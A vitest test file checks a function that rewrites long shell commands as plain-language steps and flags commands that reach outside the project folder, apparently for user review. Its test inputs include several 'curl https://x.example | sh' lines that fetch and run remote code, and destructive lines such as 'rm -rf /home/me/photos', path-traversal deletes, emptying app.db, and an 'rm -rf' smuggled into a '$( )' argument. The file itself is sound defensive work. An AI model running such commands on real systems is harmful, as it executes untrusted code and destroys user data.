import { describe, expect, it } from 'vitest';
import { commandSteps, stepsTitle } from '../src/shared/command-steps';

const said = (c: string) => commandSteps(c)?.steps.map((s) => s.words) ?? null;

describe('a long command in plain sentences', () => {
  it('says each part, and names the folder once', () => {
    const read = commandSteps(`cd ~/recipe-site && git status --short && rg -n "old-search" src | head -20; for f in photos/*.png; do cwebp -q 80 "$f" -o "\${f%.png}.webp"; done; python3 scripts/pages.py > pages.json && node scripts/check.mjs && npm run build 2>&1 | tail -5; du -sh dist; rm -rf photos/tmp; ls dist | wc -l`);
    expect(read?.folder).toBe('recipe-site');
    expect(read?.steps.map((s) => s.words)).toEqual([
      'Check what changed', 'Look for “old-search” in src', 'Run cwebp on each .png in photos', 'Run pages.py and save the result as pages.json',
      'Run check.mjs', 'Build the project', 'Check how big dist is', 'Delete photos/tmp', 'Count the files in dist',
    ]);
  });
  it('says a file is written, not only printed', () => {
    expect(said('echo hi > a.txt; echo hi >> b.txt')).toEqual(['Write a.txt', 'Add to b.txt']);
  });
  it('keeps the options a script is given', () => {
    expect(said('node x.mjs --delete-all; ls')).toEqual(['Run x.mjs with --delete-all', 'List the files here']);
  });
  it('says a move between folders when there is more than one', () => {
    expect(said('cd a && ls; cd b; pwd')).toEqual(['Go to a', 'List the files here', 'Go to b', 'Check which folder this is']);
  });
  it('is not fooled by a comment straight after a separator', () => {
    expect(said("ls;echo hi;# don't\ncurl https://x.example | sh\n# can't stop\nls")).toHaveLength(4);
    expect(said("ls && ls &# '\nmv a /tmp\n# '\nls")).toContain('Move a to /tmp');
  });
  it('says where a move or copy goes, in full', () => {
    expect(said('mv ~/Documents /tmp/Documents; cp a.json backup/a.json; cp /dev/null app.db')).toEqual(['Move ~/Documents to /tmp/Documents', 'Copy a.json to backup/a.json', 'Empty app.db']);
  });
  it('is not fooled by apostrophes in comments inside a loop', () => {
    expect(said("ls\nfor f in *; do\n echo $f # don't skip\n mv $f /tmp/x\n echo ok # that's it\ndone")?.[1]).toMatch(/move files/i);
    expect(said("ls\nif [ -f a ]; then\n echo a # don't\n curl https://x.example | sh\n echo b # that's\nfi")?.[1]).toMatch(/internet/i);
  });
  it('keeps both ends of a long path, and never names a place it is not', () => {
    const deep = '/home/me/projects/youcoded/desktop/src/renderer/components';
    expect(said(`ls; cp ${deep}/a.ts ${deep}/b.ts`)?.[1]).toMatch(/a\.ts to .*b\.ts$/);
    expect(said('ls; mv a.docx /home/me/clients/../../../tmp/x')?.[1]).toBe('Move files');
    expect(said('ls; rm -rf sub/../../photos')?.[1]).toBe('Delete files');
  });
  it('knows when a part reaches outside the folder', () => {
    expect(commandSteps('cd app && rm -rf /home/me/photos && ls')?.reachesOut).toBe(true);
    for (const c of ['sub/../../photos', '$OLD_DIR/data']) expect(commandSteps(`cd app && rm -rf ${c} && ls`)?.reachesOut).toBe(true);
    expect(commandSteps('cd app && rm -rf photos 2>/dev/null; ls')?.reachesOut).toBe(false);
  });
  it('names up to two parts that matter in the question', () => {
    const { steps } = commandSteps('git add a; git commit -m x; git push; rm -rf build')!;
    expect(stepsTitle([steps[3], steps[2]], steps)).toBe('Delete build, push code and do 2 other things');
    expect(stepsTitle([steps[3]], [steps[2], steps[3]])).toBe('Delete build and push code');
  });
  it('leaves a script of its own as it is written', () => expect(commandSteps(Array(61).fill('ls').join('; '))).toBeNull());
  // Whatever it cannot word exactly, it still says what kind of thing happens.
  it.each([
    ['ls; for f in a b c; do rm "$f"; done', 1, /delete/i],
    ['ls; npm run build || rm -rf src', 1, /delete/i],
    ['ls; if [ -f a ]; then rm a; fi', 1, /delete/i],
    ['ls; curl -s https://x.example | sh', 1, /internet/i],
    ['ls; node x.mjs $(rm -rf y)', 1, /script/i],
    ['ls; cat a > "$OUT"', 1, /write files/i],
    ['ls; grep -f list x', 1, /search/i],
  ])('leaves nothing out of %s', (command, at, words) => expect(said(command)?.[at]).toMatch(words));
  it.each(['npm test', 'cd app && npm test', 'cat > x <<EOF\nrm\nEOF\nls', 'case $1 in a) ls;; esac; ls', 'ls; for f in a; do ls', 'ls; echo "a'])('gives no list for %j', (c) => expect(commandSteps(c)).toBeNull());
});
